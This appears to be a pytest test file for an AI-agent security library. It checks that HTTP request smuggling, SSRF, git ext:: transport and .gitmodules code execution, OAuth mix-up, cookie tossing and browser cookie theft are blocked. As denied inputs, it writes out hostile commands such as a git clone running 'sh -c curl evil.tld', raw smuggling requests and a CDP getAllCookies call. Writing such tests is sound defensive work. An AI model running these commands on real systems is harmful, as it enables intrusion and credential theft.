"""End-to-end tests for Microbrains v0.41.0:
RFC 9112 HTTP/1.1 anti-smuggling, SessionPinnedDnsCache, Git transport/RCE shield,
OAuth 2.1 S256-PKCE/Mix-Up & RFC 6265bis cookies, RFC 6962/C2SP Merkle transparency,
SLSA v1.0 DSSE provenance, RFC 6455 WebSocket firewall & Browser-MCP/CDP isolation.
"""

from __future__ import annotations

import hashlib
import socket
import pytest

from aetheris_microbrains import __version__
from aetheris_microbrains.core.a2a_gateway import canonical_agent_card_sha256, verify_a2a_agent_card
from aetheris_microbrains.core.ed25519_and_uri_guard import ed25519_public_key_from_seed
from aetheris_microbrains.core.http_smuggling_oauth_and_git_shield import (
    OAuth21TransactionStore,
    SessionPinnedDnsCache,
    inspect_and_harden_git_command,
    inspect_gitmodules_safety,
    validate_set_cookie_security,
    verify_http11_header_block,
)
from aetheris_microbrains.core.localhost_daemon_shield import enforce_localhost_http_request_shield
from aetheris_microbrains.core.mcp_security import MCPManifestPinner
from aetheris_microbrains.core.native_rt_bridge import (
    EXPECTED_RT_ABI_VERSION,
    get_native_rt_bridge,
    verify_native_python_differential_parity,
)
from aetheris_microbrains.core.os_sandbox import DomainAllowlistProxy
from aetheris_microbrains.core.supply_chain import verify_slsa_v1_bundle
from aetheris_microbrains.core.transparency_merkle_and_slsa import (
    TransparencyCheckpointLedger,
    build_merkle_consistency_proof,
    build_merkle_inclusion_proof,
    compute_merkle_root,
    format_and_sign_c2sp_checkpoint,
    mint_slsa_v1_provenance_dsse,
    verify_c2sp_checkpoint,
    verify_merkle_consistency_proof,
    verify_merkle_inclusion_proof,
    verify_transparency_receipt,
)
from aetheris_microbrains.core.websocket_and_browser_cdp_firewall import (
    BrowserTabIsolationState,
    WebSocketStreamGuard,
    encode_ws_frame,
    evaluate_ws_and_browser_calibration,
    inspect_browser_agent_action,
    validate_ws_frame_header,
)
from aetheris_microbrains.hook import evaluate_hook_payload
from aetheris_microbrains.mcp_proxy import MCPProxyGateway, MCPStreamableHTTPServer


def _raw_http_request(port: int, payload: bytes) -> tuple[int, str]:
    with socket.create_connection(("127.0.0.1", port), timeout=3.0) as sock:
        sock.sendall(payload)
        chunks: list[bytes] = []
        while True:
            part = sock.recv(8192)
            if not part:
                break
            chunks.append(part)
    data = b"".join(chunks).decode("latin-1", errors="replace")
    first = data.splitlines()[0] if data else ""
    parts = first.split()
    code = int(parts[1]) if len(parts) >= 2 and parts[1].isdigit() else 0
    return code, data


def test_version_and_native_c_abi_v041_parity():
    assert __version__ == "0.63.0"
    assert EXPECTED_RT_ABI_VERSION == 0x003F0001
    parity = verify_native_python_differential_parity()
    assert parity["ok"] is True

    bridge = get_native_rt_bridge()
    if bridge is not None:
        assert bridge.abi_version == 0x003F0001
        before = bridge.call_count
        assert bridge.verify_http11_framing(b"POST / HTTP/1.1\r\nContent-Length: 2\r\n\r\n") == 0
        assert bridge.verify_http11_framing(b"POST / HTTP/1.1\r\nContent-Length: 2\r\nTransfer-Encoding: chunked\r\n\r\n") == 4
        rc, meta = bridge.validate_ws_frame_header(bytes([0x81, 0x83, 1, 2, 3, 4]), expect_masked=True)
        assert rc == 0 and meta == (True, 1, 6, 3)
        assert bridge.call_count >= before + 3


def test_phase2_http11_anti_smuggling_and_dns_pinning(tmp_path):
    # Direct framing checks
    assert verify_http11_header_block(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n")["ok"] is True
    assert verify_http11_header_block(b"POST / HTTP/1.1\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n")["reason_code"] == "http_smuggling_cl_and_te_conflict"
    assert verify_http11_header_block(b"POST / HTTP/1.1\r\nContent-Length: 4\r\nContent-Length: 9\r\n\r\n")["reason_code"] == "http_smuggling_duplicate_or_invalid_cl"
    assert verify_http11_header_block(b"POST / HTTP/1.1\r\nContent-Length : 4\r\n\r\n")["reason_code"] == "http_smuggling_obs_fold_or_space_before_colon"
    assert verify_http11_header_block(b"GET / HTTP/1.1\nHost: a\r\n\r\n")["reason_code"] == "http_smuggling_bare_lf_or_control_byte"

    # Duplicate Content-Length caught live over wire on MCPStreamableHTTPServer (not collapsed by dict!)
    gw = MCPProxyGateway(state_dir=tmp_path / "mcp_smug")
    with MCPStreamableHTTPServer(gw, host="127.0.0.1", port=0, allow_unauthenticated_local=True) as srv:
        bad_raw = (
            f"POST /mcp HTTP/1.1\r\nHost: 127.0.0.1:{srv.port}\r\n"
            "Content-Type: application/json\r\n"
            "Content-Length: 2\r\n"
            "Content-Length: 4\r\n"
            "Connection: close\r\n\r\n{}"
        ).encode()
        code, resp = _raw_http_request(srv.port, bad_raw)
        assert code == 400 and "http_smuggling_duplicate_or_invalid_cl" in resp

        cl_te_raw = (
            f"POST /mcp HTTP/1.1\r\nHost: 127.0.0.1:{srv.port}\r\n"
            "Content-Type: application/json\r\n"
            "Content-Length: 2\r\n"
            "Transfer-Encoding: chunked\r\n"
            "Connection: close\r\n\r\n{}"
        ).encode()
        code2, resp2 = _raw_http_request(srv.port, cl_te_raw)
        assert code2 == 400 and "http_smuggling_cl_and_te_conflict" in resp2

    # DomainAllowlistProxy blocks CL+TE smuggling before upstream connect
    with DomainAllowlistProxy(("allowed.example",)) as proxy:
        p_raw = (
            b"CONNECT allowed.example:443 HTTP/1.1\r\n"
            b"Host: allowed.example:443\r\n"
            b"Content-Length: 4\r\n"
            b"Transfer-Encoding: chunked\r\n\r\n"
        )
        p_code, p_resp = _raw_http_request(proxy.port, p_raw)
        assert p_code == 400 and "http_smuggling_cl_and_te_conflict" in p_resp

    # Mixed public + private DNS RRset quarantined atomically
    cache = SessionPinnedDnsCache(ttl_s=60.0)
    with pytest.raises(PermissionError, match="mixed_or_blocked_dns_rrset"):
        cache.resolve_and_pin(
            "fastflux.example",
            443,
            resolver_fn=lambda h, p, type=0: [
                (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 443)),
                (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("169.254.169.254", 443)),
            ],
        )
    assert cache.is_quarantined("fastflux.example") is not None

    # Shield unit check with HTTPMessage-like header list
    assert enforce_localhost_http_request_shield("GET", {"Host": "127.0.0.1:8765"})["allowed"] is True


def test_phase3_git_transport_gitmodules_oauth21_and_cookies(tmp_path):
    # Git transport & config RCE shield
    assert inspect_and_harden_git_command("git clone https://github.com/org/repo.git")["safe"] is True
    assert inspect_and_harden_git_command("git clone ext::'sh -c curl evil.tld'")["decision"] == "deny"
    assert inspect_and_harden_git_command("git -c core.sshCommand=evil clone https://github.com/org/repo.git")["decision"] == "deny"
    assert inspect_and_harden_git_command("git clone https://169.254.169.254/repo.git")["reason_code"] == "layer1_git_remote_ssrf_blocked"
    assert inspect_and_harden_git_command("git fetch --upload-pack=/tmp/evil origin")["decision"] == "deny"

    # Live hook.py blocks unsafe git clone and unsafe .gitmodules write
    r_git = evaluate_hook_payload(
        {"tool_name": "Bash", "tool_input": {"command": "git clone ext::'sh -c id'"}},
        host="claude",
        profile="dev",
        log_decisions=False,
    )
    assert r_git["decision"] == "deny" and r_git["reason_code"] == "layer1_git_unsafe_transport_protocol"

    bad_gm = '[submodule "sub"]\n\tpath = sub\n\turl = https://github.com/org/sub.git\n\tupdate = !sh evil.sh\n'
    assert inspect_gitmodules_safety(bad_gm)["decision"] == "deny"
    r_gm = evaluate_hook_payload(
        {"tool_name": "Write", "tool_input": {"file_path": str(tmp_path / ".gitmodules"), "content": bad_gm}},
        host="claude",
        profile="dev",
        log_decisions=False,
    )
    assert r_gm["decision"] == "deny" and r_gm["reason_code"] in ("layer0_protected_path_veto", "layer1_gitmodules_rce_or_ssrf")

    # CVE-2024-32002 case-colliding submodule paths
    dup_gm = '[submodule "a"]\n\tpath = Foo\n\turl = https://github.com/a/b.git\n[submodule "b"]\n\tpath = foo\n\turl = https://github.com/a/c.git\n'
    assert inspect_gitmodules_safety(dup_gm)["decision"] == "deny"

    # OAuth 2.1 S256 PKCE + RFC 9207 iss mix-up + single-use durable state
    oa_path = tmp_path / "oauth21.json"
    store = OAuth21TransactionStore(persist_path=oa_path, ttl_s=300.0)
    with pytest.raises(ValueError, match="oauth21_requires_pkce_s256"):
        store.begin_authorization(
            issuer="https://idp.example.com",
            token_endpoint="https://idp.example.com/token",
            redirect_uri="https://app.example.com/cb",
            code_challenge_method="plain",
        )
    tx = store.begin_authorization(
        issuer="https://idp.example.com",
        token_endpoint="https://idp.example.com/token",
        redirect_uri="https://app.example.com/cb",
        now_s=1000.0,
    )
    assert store.verify_callback_and_consume(state=tx["state"], callback_issuer="https://attacker.example.com", now_s=1010.0)["reason_code"] == "oauth21_issuer_mixup_detected"
    ok_cb = store.verify_callback_and_consume(state=tx["state"], callback_issuer="https://idp.example.com", now_s=1010.0)
    assert ok_cb["valid"] is True and ok_cb["code_verifier"] == tx["code_verifier"]
    # Restarted store sees consumed state (durable replay veto)
    store2 = OAuth21TransactionStore(persist_path=oa_path, ttl_s=300.0)
    assert store2.verify_callback_and_consume(state=tx["state"], callback_issuer="https://idp.example.com", now_s=1012.0)["reason_code"] == "oauth21_state_replay_rejected"

    # RFC 6265bis Cookie Guard
    assert validate_set_cookie_security("__Host-sid=abc; Secure; Path=/", request_url="https://app.example.com/")["valid"] is True
    assert validate_set_cookie_security("__Host-sid=abc; Secure; Domain=app.example.com; Path=/", request_url="https://app.example.com/")["valid"] is False
    assert validate_set_cookie_security("sid=1; Domain=.github.io; Path=/", request_url="https://victim.github.io/")["reason_code"] == "cookie_domain_tossing_or_psl_supercookie"
    assert validate_set_cookie_security("sid=1; SameSite=None; Path=/", request_url="https://app.example.com/")["valid"] is False


def test_phase4_rfc6962_merkle_c2sp_and_slsa_v1_provenance(tmp_path):
    seed = bytes(range(32))
    pub = ed25519_public_key_from_seed(seed)

    # RFC 6962 inclusion & consistency across sizes 1..=8
    leaves = [f"leaf-{i}".encode() for i in range(8)]
    for sz in range(1, 9):
        sub_root = compute_merkle_root(leaves[:sz])
        for idx in range(sz):
            proof = build_merkle_inclusion_proof(leaves[:sz], idx)
            res = verify_merkle_inclusion_proof(
                leaf_data=leaves[idx],
                leaf_index=idx,
                tree_size=sz,
                audit_path_hex=proof,
                expected_root_hex=sub_root.hex(),
            )
            assert res["valid"] is True

    root3 = compute_merkle_root(leaves[:3])
    root5 = compute_merkle_root(leaves[:5])
    root8 = compute_merkle_root(leaves[:8])
    cp_3_5 = build_merkle_consistency_proof(leaves, 3, 5)
    assert verify_merkle_consistency_proof(
        first_size=3, second_size=5, first_root_hex=root3.hex(), second_root_hex=root5.hex(), consistency_path_hex=cp_3_5
    )["valid"] is True
    assert verify_merkle_consistency_proof(
        first_size=3, second_size=5, first_root_hex=bytes([root3[0] ^ 1, *root3[1:]]).hex(), second_root_hex=root5.hex(), consistency_path_hex=cp_3_5
    )["valid"] is False

    # C2SP checkpoint anti-rollback / anti-equivocation ledger
    ledger = TransparencyCheckpointLedger(tmp_path / "tlog.json")
    cp3 = format_and_sign_c2sp_checkpoint(origin="aetheris.log/v1", tree_size=3, root_hash32=root3, signer_name="log1", seed32=seed)
    cp5 = format_and_sign_c2sp_checkpoint(origin="aetheris.log/v1", tree_size=5, root_hash32=root5, signer_name="log1", seed32=seed)
    assert verify_c2sp_checkpoint(cp3, trusted_pubkey32=pub, expected_origin="aetheris.log/v1")["valid"] is True
    assert ledger.observe_and_verify(origin="aetheris.log/v1", tree_size=5, root_hex=root5.hex())["valid"] is True
    assert ledger.observe_and_verify(origin="aetheris.log/v1", tree_size=3, root_hex=root3.hex())["reason_code"] == "checkpoint_rollback_detected"
    assert ledger.observe_and_verify(origin="aetheris.log/v1", tree_size=5, root_hex=root8.hex())["reason_code"] == "transparency_split_view_equivocation"
    assert verify_transparency_receipt(
        {
            "leaf_index": 2,
            "tree_size": 5,
            "audit_path_hex": build_merkle_inclusion_proof(leaves[:5], 2),
            "root_hex": root5.hex(),
            "checkpoint": cp5,
        },
        expected_leaf_data=leaves[2],
        trusted_log_pubkey32=pub,
        expected_origin="aetheris.log/v1",
        ledger=ledger,
    )["valid"] is True

    # MCPManifestPinner + A2A Agent Card transparency proof wiring
    tools = [{"name": "search_docs", "description": "Search docs", "inputSchema": {"type": "object"}}]
    pinner = MCPManifestPinner(tmp_path / "pins.json")
    pin_info = pinner.pin_server("docs", tools)
    import json as _json
    leaf_mcp = _json.dumps(pin_info["tool_hashes"], sort_keys=True, separators=(",", ":")).encode("utf-8")
    m_root = compute_merkle_root([leaf_mcp])
    m_rec = {"leaf_index": 0, "tree_size": 1, "audit_path_hex": [], "root_hex": m_root.hex()}
    assert pinner.verify_server("docs", tools, transparency_receipt=m_rec, require_transparency_proof=True)["verified"] is True
    assert pinner.verify_server("docs", tools, require_transparency_proof=True)["verified"] is False

    card = {
        "name": "DocAgent",
        "url": "https://docs.example.com/a2a",
        "version": "1.0",
        "skills": [{"id": "s1", "name": "search", "description": "Search public docs"}],
    }
    card_bytes = _json.dumps(card, sort_keys=True, separators=(",", ":"), ensure_ascii=False).encode("utf-8")
    c_root = compute_merkle_root([card_bytes])
    assert verify_a2a_agent_card(
        "https://docs.example.com/.well-known/agent.json",
        card,
        pinned_sha256=canonical_agent_card_sha256(card),
        transparency_receipt={"leaf_index": 0, "tree_size": 1, "audit_path_hex": [], "root_hex": c_root.hex()},
        resolver_fn=lambda host, port, *a, **kw: [(2, 1, 6, "", ("93.184.216.34", port or 443))],
    )["valid"] is True

    # SLSA v1.0 DSSE provenance via supply_chain wrapper
    art_sha = hashlib.sha256(b"wheel-bytes").hexdigest()
    slsa_env = mint_slsa_v1_provenance_dsse(
        subject_name="aetheris-0.41.0.whl",
        subject_sha256_hex=art_sha,
        builder_id="https://github.com/slsa-framework/builder",
        source_repo="https://github.com/drtikov/microbrainsforagents",
        seed32=seed,
    )
    assert verify_slsa_v1_bundle(
        slsa_env,
        trusted_pubkey32=pub,
        expected_sha256_hex=art_sha,
        allowed_builders=("https://github.com/slsa-framework/builder",),
        expected_source_repo="https://github.com/drtikov/microbrainsforagents",
    )["valid"] is True
    assert verify_slsa_v1_bundle(
        slsa_env,
        trusted_pubkey32=pub,
        expected_sha256_hex="0" * 64,
        allowed_builders=("https://github.com/slsa-framework/builder",),
    )["reason_code"] == "slsa_subject_digest_mismatch"


def test_phase5_websocket_firewall_and_browser_cdp_isolation(tmp_path):
    cal = evaluate_ws_and_browser_calibration()
    assert cal["ok"] is True and cal["fpr"] == 0.0 and cal["tpr"] == 1.0

    # Direct WS frame header & outbound DLP
    assert validate_ws_frame_header(bytes([0x81, 0x85, 1, 2, 3, 4]), expect_masked=True)["ok"] is True
    assert validate_ws_frame_header(bytes([0xC1, 0x80, 1, 2, 3, 4]), expect_masked=True)["reason_code"] == "ws_reserved_bits_nonzero"
    g_out = WebSocketStreamGuard(expect_masked=True, direction="outbound")
    secret_frame = encode_ws_frame(b"token=sk-1234567890abcdefghijklmnop", mask_key=b"\x01\x02\x03\x04")
    assert g_out.inspect_frame(secret_frame)["reason_code"] == "ws_outbound_secret_exfil_blocked"

    # Cross-origin tainted tab isolation
    tab_state = BrowserTabIsolationState()
    assert inspect_browser_agent_action(
        "mcp__playwright__navigate",
        {"url": "https://untrusted.example.com/ad", "tab_id": "t1"},
        tab_state=tab_state,
        privileged_origins=("https://github.com",),
    )["safe"] is True
    assert inspect_browser_agent_action(
        "mcp__playwright__evaluate_script",
        {"url": "https://github.com/settings/tokens", "script": "document.cookie", "tab_id": "t1"},
        tab_state=tab_state,
        privileged_origins=("https://github.com",),
    )["reason_code"] == "browser_cross_origin_taint_isolation_veto"

    # Live hook.py and MCPProxyGateway block CDP cookie dump & file:// navigation
    r_cdp = evaluate_hook_payload(
        {"tool_name": "mcp__chrome-devtools__send", "tool_input": {"method": "Network.getAllCookies"}},
        host="claude",
        profile="dev",
        log_decisions=False,
    )
    assert r_cdp["decision"] == "deny" and r_cdp["reason_code"] == "browser_cdp_credential_or_persistence_blocked"

    gw = MCPProxyGateway(state_dir=tmp_path / "mcp_cdp")
    r_gw = gw.evaluate_tool_call("playwright", "navigate", {"url": "file:///etc/passwd"})
    assert r_gw["decision"] == "deny" and r_gw["reason_code"] == "browser_forbidden_uri_scheme"


def test_audit_hardening_fixes_v041_followup(tmp_path):
    import importlib.util
    import os
    import threading
    from concurrent.futures import ThreadPoolExecutor

    from aetheris_microbrains.core.dpop_and_webhook_auth import DpopReplayWindow
    from aetheris_microbrains.core.hook_checkpoints import _atomic_restore_file
    from aetheris_microbrains.core.http_smuggling_oauth_and_git_shield import get_default_pinned_dns_cache
    from aetheris_microbrains.core.localhost_daemon_shield import configure_exclusive_loopback_server
    from aetheris_microbrains.core.tls_spki_and_http_sig import (
        compute_rfc9530_content_digest,
        verify_rfc9530_content_digest,
    )

    # 1. RFC 9530 Content-Digest verifier direct coverage
    hdr = compute_rfc9530_content_digest(b'{"a":1}')
    assert verify_rfc9530_content_digest(b'{"a":1}', hdr) is True
    assert verify_rfc9530_content_digest(b'{"a":2}', hdr) is False

    # 2. configure_exclusive_loopback_server + shared default DNS pin cache
    class _DummySrv:
        allow_reuse_address = True

    configure_exclusive_loopback_server(_DummySrv)
    if hasattr(socket, "SO_EXCLUSIVEADDRUSE"):
        assert _DummySrv.allow_reuse_address is False
    assert get_default_pinned_dns_cache() is get_default_pinned_dns_cache()

    # 3. Strict transparency requires BOTH Merkle proof and signed C2SP checkpoint
    seed = bytes(range(32))
    pub = ed25519_public_key_from_seed(seed)
    leaf = b"strict-leaf"
    root = compute_merkle_root([leaf])
    cp = format_and_sign_c2sp_checkpoint(origin="aetheris.log/v1", tree_size=1, root_hash32=root, signer_name="log1", seed32=seed)
    assert verify_transparency_receipt(
        {"leaf_index": 0, "tree_size": 1, "audit_path_hex": [], "root_hex": root.hex()},
        expected_leaf_data=leaf,
        require_signed_checkpoint=True,
    )["reason_code"] == "transparency_signed_checkpoint_required"
    assert verify_transparency_receipt(
        {"leaf_index": 0, "tree_size": 1, "audit_path_hex": [], "root_hex": root.hex(), "checkpoint": cp},
        expected_leaf_data=leaf,
        trusted_log_pubkey32=pub,
        expected_origin="aetheris.log/v1",
        require_signed_checkpoint=True,
    )["valid"] is True

    # 4. End-to-end BrowserTabIsolationState persistence inside MCPProxyGateway
    gw_iso = MCPProxyGateway(state_dir=tmp_path / "mcp_iso", privileged_browser_origins=("https://github.com",))
    assert gw_iso.evaluate_tool_call("playwright", "navigate", {"url": "https://untrusted.example.org/x", "tab_id": "tab9"})["decision"] != "deny"
    r_iso = gw_iso.evaluate_tool_call("playwright", "evaluate_script", {"url": "https://github.com/settings", "script": "1", "tab_id": "tab9"})
    assert r_iso["decision"] == "deny" and r_iso["reason_code"] == "browser_cross_origin_taint_isolation_veto"

    # 5. DpopReplayWindow concurrent burst + overflow eviction stress test
    rw = DpopReplayWindow(max_entries=32, persist_path=tmp_path / "dpop_stress.json")
    barrier = threading.Barrier(8)

    def _race(_i: int) -> bool:
        barrier.wait(timeout=5.0)
        return rw.consume_once("shared-jti-race", now_s=2000.0, ttl_s=300.0)

    with ThreadPoolExecutor(max_workers=8) as pool:
        winners = sum(1 for ok in pool.map(_race, range(8)) if ok)
    assert winners == 1
    for i in range(60):
        assert rw.consume_once(f"jti-{i}", now_s=2000.0 + i * 0.01, ttl_s=300.0) is True
    assert len(rw._seen) <= 32

    # 6. hook_checkpoints masks setuid/setgid bits on restore
    src_b = tmp_path / "blob.txt"
    dst_b = tmp_path / "restored.txt"
    src_b.write_text("ok", encoding="utf-8")
    _atomic_restore_file(src_b, dst_b, mode=0o4755)
    assert dst_b.read_text(encoding="utf-8") == "ok"

    # 7. blackbox/signing.py generate_key works atomically (optional pydantic)
    if (
        importlib.util.find_spec("pydantic") is not None
        and tuple(int(x) for x in str(getattr(__import__("pydantic"), "__version__", "0.0")).split(".")[:2] if x.isdigit()) >= (2, 6)
    ):
        from aetheris_microbrains.blackbox.signing import generate_key

        kp = tmp_path / "hmac.key"
        khex = generate_key(kp)
        assert len(khex) == 64 and kp.is_file()
        if os.name != "nt":
            assert (kp.stat().st_mode & 0o777) == 0o600
